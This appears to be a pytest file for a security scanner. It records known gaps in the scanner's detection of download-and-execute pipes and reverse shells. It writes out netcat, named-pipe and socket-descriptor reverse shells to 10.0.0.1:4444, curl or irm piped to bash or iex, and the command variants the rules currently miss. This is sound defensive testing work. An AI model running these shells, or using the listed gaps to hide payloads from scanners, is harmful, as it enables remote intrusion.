"""Known gaps of what the rules read of a command (final review, wave B1).

SECURITY.md lists each of these. A test named `test_known_gap_*` asserts what the scan does today,
so a change that closes a gap turns it red and the sentence of SECURITY.md has to change with it.
Every line is joined from parts at run time and none is run; a control beside each gap shows the
neighbouring form that IS read, so a test cannot pass because the whole rule stopped reading.

- RULES-3: the PowerShell form of `SCAN-EXEC-001` (a download piped to `iex`) keeps the ampersand
  stop, so a redirect of the error stream before that pipe hides it; a line that ends in `|&` is
  not joined to the next line.
- RULES-4 and RULES-5: what `SCAN-NET-003` still does not read of a shell on a connection
  descriptor: redirects written before the shell word, the redirects of an `exec` of the current
  shell, a descriptor that is a shell variable, three outputs before the input, an option that
  takes an argument, a plus option, a long option with a dash in its name, a command string before
  the redirect, a seventh option, netcat told by -e or -c to run a program that is not a shell.
- RULES-6: a form that needs two commands (a named pipe and its shell, an exec on a socket device
  and its shell) is read only when they stand on one logical line; a semicolon, `&&` or `||` at
  the end of a line does not join the next line.
- RULES-7 and DOCS-2: a decoded payload or a download piped to an interpreter that only reads its
  input as data, or to `python3 -c`, `node -e` or a script, is read as a run (critical): the rule
  reads the shape of the pipe.
"""

import pytest

from tests.security.test_known_gaps_parts import (
    BASH,
    CURL,
    DECODE,
    DEVICE,
    EXEC_RULE,
    IEX,
    MKFIFO,
    NETCAT,
    NODE,
    PIPE,
    PYTHON,
    SH,
    SHELL_RULE,
    URL,
    WGET,
    Kind,
    critical,
    of_rule,
    read_lines,
    written,
)

KINDS: tuple[Kind, ...] = ("script", "skill_md")
SOCKET = f"exec 3<>{DEVICE}"
SIX_OPTIONS = "-i -l --norc --login --noprofile -x"
SEVEN_OPTIONS = f"{SIX_OPTIONS} -v"
PIPE_AND = PIPE + "&"

# --- RULES-3 --------------------------------------------------------------------------------------


@pytest.mark.parametrize("kind", KINDS)
@pytest.mark.parametrize("downloader", [f"irm {URL}", f"{CURL} {URL}"])
def test_known_gap_a_redirect_of_the_error_stream_before_a_pipe_to_iex_hides_the_powershell_form(
    kind: Kind, downloader: str
) -> None:
    assert EXEC_RULE not in read_lines(kind, f"{downloader} 2>&1 {PIPE} {IEX}")


@pytest.mark.parametrize("kind", KINDS)
def test_the_powershell_form_without_the_redirect_and_the_shell_form_with_it_are_read(
    kind: Kind,
) -> None:
    assert EXEC_RULE in read_lines(kind, f"irm {URL} {PIPE} {IEX}")
    assert EXEC_RULE in read_lines(kind, f"{CURL} {URL} 2>&1 {PIPE} {BASH}")


def test_known_gap_a_line_that_ends_in_a_pipe_with_an_ampersand_is_not_joined_to_the_next() -> None:
    assert EXEC_RULE not in read_lines("script", f"{CURL} {URL} {PIPE_AND}", BASH)


@pytest.mark.parametrize("kind", KINDS)
def test_a_line_that_starts_with_a_pipe_and_an_ampersand_joins_the_line_above_it(
    kind: Kind,
) -> None:
    assert EXEC_RULE in read_lines(kind, f"{CURL} {URL}", f"{PIPE_AND} {BASH}")


def test_a_line_that_ends_in_a_pipe_joins_the_next_line_in_a_script() -> None:
    assert EXEC_RULE in read_lines("script", f"{CURL} {URL} {PIPE}", BASH)


# --- RULES-4 and RULES-5 -------------------------------------------------------------------------

UNREAD_SHELLS: dict[str, str] = {
    "redirects before the shell word": f"0<&3 1>&3 2>&3 {BASH}",
    "the redirects of an exec of the current shell": f"exec >&3 2>&3 <&3; {BASH}",
    "a descriptor that is a shell variable": f"{BASH} -i >&$fd <&$fd",
    "three outputs before the input": f"{BASH} -i >&3 >&3 >&3 <&3",
    "an option that takes an argument": f"{BASH} -o posix >&3 <&3",
    "an option with a file as its argument": f"{BASH} --rcfile x.rc >&3 <&3",
    "a plus option": f"{BASH} +x >&3 <&3",
    "a long option with a dash in its name": f"{BASH} --init-file x >&3 <&3",
    "a seventh option": f"{BASH} {SEVEN_OPTIONS} >&3 <&3",
    "a command string before the redirect": f"{BASH} -c 'bash -i' >& {DEVICE} 0>&1",
    "an option with a digit in it": f"{BASH} -i2 >&3 <&3",
}
READ_SHELLS: dict[str, str] = {
    "the input first": f"{BASH} -i <&3 >&3",
    "the output first": f"{BASH} -i >&3 <&3",
    "two outputs before the input": f"{BASH} -i >&3 2>&3 <&3",
    "six options": f"{BASH} {SIX_OPTIONS} >&3 <&3",
    "a pipe from the socket into a shell": f"{SOCKET}; cat <&3 {PIPE} {SH} >&3",
    "a loop that runs the line it reads": f"{SOCKET}; while read line; do $line >&3; done <&3",
}


@pytest.mark.parametrize("kind", KINDS)
@pytest.mark.parametrize("line", UNREAD_SHELLS.values(), ids=UNREAD_SHELLS.keys())
def test_known_gap_a_shell_on_a_descriptor_in_one_of_these_forms_is_not_read(
    kind: Kind, line: str
) -> None:
    assert SHELL_RULE not in read_lines(kind, line)


@pytest.mark.parametrize("kind", KINDS)
@pytest.mark.parametrize("line", READ_SHELLS.values(), ids=READ_SHELLS.keys())
def test_a_shell_on_a_descriptor_in_one_of_these_forms_is_read(kind: Kind, line: str) -> None:
    assert SHELL_RULE in read_lines(kind, line)


def test_known_gap_the_pipe_from_the_socket_is_read_only_when_the_exec_is_on_the_same_line() -> (
    None
):
    assert SHELL_RULE not in read_lines("script", f"cat <&3 {PIPE} {SH} >&3")


NETCAT_PROGRAMS: dict[str, str] = {
    "-e, a program that is not a shell": f"{NETCAT} -e /usr/bin/{PYTHON} 10.0.0.1 4444",
    "-c, a program that is not a shell": f"{NETCAT} -c /usr/bin/{PYTHON} 10.0.0.1 4444",
    "-e with the program after an equals sign": f"{NETCAT} -e={SH} 10.0.0.1 4444",
}
NETCAT_READ: dict[str, str] = {
    "-e, a shell": f"{NETCAT} -e /bin/{SH} 10.0.0.1 4444",
    "-e, a shell glued to the flag": f"{NETCAT} -e/bin/{SH} 10.0.0.1 4444",
    "-e, a shell glued and quoted": f"{NETCAT} -e'/bin/{SH}' 10.0.0.1 4444",
    "-c, a shell": f"{NETCAT} -c {BASH} 10.0.0.1 4444",
    "--exec, any program": f"{NETCAT} --exec /usr/bin/{PYTHON} 10.0.0.1 4444",
    "--sh-exec, any program": f"{NETCAT} --sh-exec /usr/bin/{PYTHON} 10.0.0.1 4444",
}


@pytest.mark.parametrize("line", NETCAT_PROGRAMS.values(), ids=NETCAT_PROGRAMS.keys())
def test_known_gap_netcat_told_by_a_short_option_to_run_a_program_that_is_no_shell_is_not_read(
    line: str,
) -> None:
    assert SHELL_RULE not in read_lines("script", line)


@pytest.mark.parametrize("line", NETCAT_READ.values(), ids=NETCAT_READ.keys())
def test_netcat_told_to_run_a_shell_by_a_short_option_or_any_program_by_a_long_one_is_read(
    line: str,
) -> None:
    assert SHELL_RULE in read_lines("script", line)


# --- RULES-6 -------------------------------------------------------------------------------------

FIFO_CONNECT = f"cat /tmp/f {PIPE} /bin/{SH} -i 2>&1 {PIPE} {NETCAT} 10.0.0.1 4444 > /tmp/f"
TWO_LINES: dict[str, tuple[str, ...]] = {
    "a named pipe on one line, its shell and netcat on the next": (
        f"{MKFIFO} /tmp/f",
        FIFO_CONNECT,
    ),
    "a named pipe, a semicolon at the end of its line": (f"{MKFIFO} /tmp/f;", FIFO_CONNECT),
    "a named pipe, && at the end of its line": (f"{MKFIFO} /tmp/f &&", FIFO_CONNECT),
    "a named pipe, || at the end of its line": (f"{MKFIFO} /tmp/f ||", FIFO_CONNECT),
    "an exec on a socket device, then a shell on the next line": (SOCKET, f"{BASH} <&3"),
    "an exec on a socket device, && at the end of its line": (f"{SOCKET} &&", f"{BASH} <&3"),
    "an exec on a socket device, a loop over three lines": (
        SOCKET,
        "while read line; do",
        "  $line >&3",
        "done <&3",
    ),
}
ONE_LOGICAL_LINE: dict[str, tuple[str, ...]] = {
    "a named pipe, a semicolon, its shell and netcat": (f"{MKFIFO} /tmp/f; {FIFO_CONNECT}",),
    "a named pipe, a pipe at the end of the line": (
        f"{MKFIFO} /tmp/f; cat /tmp/f {PIPE} /bin/{SH} -i 2>&1 {PIPE}",
        f"{NETCAT} 10.0.0.1 4444 > /tmp/f",
    ),
    "an exec on a socket device and a shell on one line": (f"{SOCKET}; {BASH} <&3",),
    "an exec on a socket device, a pipe at the end of its line": (
        f"{SOCKET} {PIPE}",
        f"{BASH} <&3",
    ),
}


@pytest.mark.parametrize("lines", TWO_LINES.values(), ids=TWO_LINES.keys())
def test_known_gap_a_form_that_needs_two_commands_on_two_lines_is_not_read(
    lines: tuple[str, ...],
) -> None:
    assert SHELL_RULE not in read_lines("script", *lines)


@pytest.mark.parametrize("lines", ONE_LOGICAL_LINE.values(), ids=ONE_LOGICAL_LINE.keys())
def test_the_same_commands_on_one_logical_line_are_read(lines: tuple[str, ...]) -> None:
    assert SHELL_RULE in read_lines("script", *lines)


@pytest.mark.parametrize("ending", ["&&", "||", ";"])
def test_known_gap_a_line_that_ends_in_a_control_operator_does_not_join_the_pipe_below_it(
    ending: str,
) -> None:
    assert EXEC_RULE not in read_lines("script", f"{CURL} {URL} {ending}", f"{PIPE} {BASH}")


# --- RULES-7 and DOCS-2 --------------------------------------------------------------------------

READ_AS_DATA = "import sys,json;print(json.load(sys.stdin))"
FALSE_ALARMS: dict[str, str] = {
    "a decoded token claim read by python -c": (
        f"echo $JWT {PIPE} cut -d. -f2 {PIPE} {DECODE} {PIPE} {PYTHON} -c '{READ_AS_DATA}'"
    ),
    "a decoded payload read by a script of python": (
        f"echo $X {PIPE} {DECODE} {PIPE} {PYTHON} report.py"
    ),
    "a decrypted file read by a script of python": (
        f"openssl enc -d -aes-256-cbc -in f.enc {PIPE} {PYTHON} analyze.py"
    ),
    "a download read by python -c": f"{CURL} -s {URL} {PIPE} {PYTHON} -c '{READ_AS_DATA}'",
    "a download read by node -e": f"{CURL} -s {URL} {PIPE} {NODE} -e 'console.log(1)'",
    "a download read by a script of python": f"{WGET} -qO- {URL} {PIPE} {PYTHON} parse.py",
}
CLEAN_READERS: dict[str, str] = {
    "a decoded payload read by jq": f"cat f {PIPE} {DECODE} {PIPE} jq .",
    "a decoded payload read by the pretty-printer": (
        f"cat f {PIPE} {DECODE} {PIPE} {PYTHON} -m json.tool"
    ),
    "a download read by jq": f"{CURL} -s {URL} {PIPE} jq .",
}


@pytest.mark.parametrize("kind", KINDS)
@pytest.mark.parametrize("line", FALSE_ALARMS.values(), ids=FALSE_ALARMS.keys())
def test_known_gap_a_pipe_to_an_interpreter_that_only_reads_data_is_read_as_a_run(
    kind: Kind, line: str
) -> None:
    assert critical(of_rule(written(kind, line), EXEC_RULE, kind))


@pytest.mark.parametrize("kind", KINDS)
@pytest.mark.parametrize("line", CLEAN_READERS.values(), ids=CLEAN_READERS.keys())
def test_a_pipe_to_a_reader_that_runs_nothing_is_not_read_as_a_run(kind: Kind, line: str) -> None:
    assert EXEC_RULE not in read_lines(kind, line)
